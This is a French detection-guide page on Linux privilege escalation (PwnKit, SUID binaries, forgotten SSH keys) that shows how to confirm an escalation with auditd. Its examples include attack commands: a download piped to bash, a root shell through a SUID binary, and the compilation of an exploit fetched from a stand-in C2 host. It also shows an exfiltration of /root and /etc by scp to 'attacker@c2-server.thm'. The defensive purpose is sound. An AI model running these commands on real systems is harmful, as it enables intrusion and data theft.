---
title: "Élévation de privilèges sous Linux"
description: "Entré avec un compte de service limité, l'attaquant devient root par un exploit, une mauvaise configuration SUID ou une clé oubliée."
tags: [linux, root, suid, pwnkit, auditd]
updated: 2026-11-19
draft: false
type: technique
attack_id: T1068
tactic: privilege-escalation
severity: high
platforms: [Linux]
data_sources: [auditd]
related:
  - 03-menaces-detection/execution/reverse-shell
  - 03-menaces-detection/discovery/decouverte-du-systeme
---

## Description

Un accès initial par une faille web ou un exploit donne souvent un compte de service limité (`www-data`, `serviceuser`) : parfois enfermé dans un dossier comme `/var/www/html`, parfois sans droit de télécharger ou de lancer un malware. Pour aller plus loin, l'attaquant cherche à devenir root. La découverte lui dit comment :

| Faiblesse | Découverte, puis élévation |
| --- | --- |
| Système ancien | `uname -a` montre un Ubuntu 16.04 non mis à jour : l'attaquant lance un exploit comme PwnKit, `wget hxxp[://]bad[.]thm/pwnkit.sh \| bash`. |
| Binaire SUID | `find /bin -perm 4000` trouve `env` avec le bit SUID : `/bin/env /bin/bash -p` donne un shell root. |
| Clé oubliée | `ls /etc/ssh` montre un fichier `ssh-backup-key` non protégé : `ssh root@127.0.0.1 -i ssh-backup-key`. |

## Ce qu'on observe

Les techniques sont trop nombreuses (des centaines de mauvaises configurations SUID, des milliers de failles logicielles) pour toutes les détecter une à une. Plus universel : détecter **ce qui les entoure**. Exemple en trois temps :

```bash title="découverte, élévation par PwnKit, puis exfiltration en root"
# 1. Rafale de découverte
whoami                                                # répond "www-data"
id; pwd; ls -la; crontab -l
ps aux | egrep "edr|splunk|elastic"                   # outils de sécurité présents ?
uname -r                                              # vieux noyau 4.4

# 2. Téléchargement dans un dossier temporaire
wget hxxp[://]c2-server[.]thm/pwnkit.c -O /tmp/pwnkit.c
gcc /tmp/pwnkit.c -o /tmp/pwnkit
chmod +x /tmp/pwnkit
/tmp/pwnkit

# 3. Exfiltration en root
whoami                                                # répond maintenant "root"
tar czf dump.tar.gz /root /etc/
scp dump.tar.gz attacker@c2-server.thm:~
```

Pour confirmer que l'élévation a réussi : comparer l'**utilisateur effectif** (`uid`) avant et après l'exploit. S'il change, l'attaquant a gagné des privilèges.

```text title="pwnkit lancé par serviceuser, qui ouvre un shell root"
root@thm-vm:~$ ausearch -i -x pwnkit
type=PROCTITLE msg=audit(09/19/25 17:56:12.154:416) : proctitle=/tmp/pwnkit
type=SYSCALL msg=audit(09/19/25 17:56:12.154:416) : ppid=24302 pid=24304 auid=unset uid=serviceuser key=exec

root@thm-vm:~$ ausearch -i --ppid 24304
type=PROCTITLE msg=audit(09/19/25 17:56:12.807:418) : proctitle=bash
type=SYSCALL msg=audit(09/19/25 17:56:12.807:418) : ppid=24304 pid=24310 auid=unset uid=root key=exec

root@thm-vm:~$ ausearch -i --ppid 24310
type=PROCTITLE msg=audit(09/19/25 17:56:15.225:424) : proctitle=whoami
type=SYSCALL msg=audit(09/19/25 17:56:15.225:424) : ppid=24310 pid=24312 auid=unset uid=root key=exec
```

## Détection

### auditd

:::etapes
1. **Repérer ce qui entoure**
   Une rafale de [découverte](../discovery/decouverte-du-systeme.md), un [téléchargement](../command-and-control/telechargement-d-outils.md) dans `/tmp`, une exfiltration.
2. **Trouver le binaire suspect**
   `ausearch -i -x <nom>` : noter son `uid`.
3. **Comparer avec ses enfants**
   `ausearch -i --ppid <pid>` : un `uid=root` sous un parent qui ne l'était pas confirme l'élévation.
:::

## Faux positifs

À compléter.

## Réponse

À compléter.
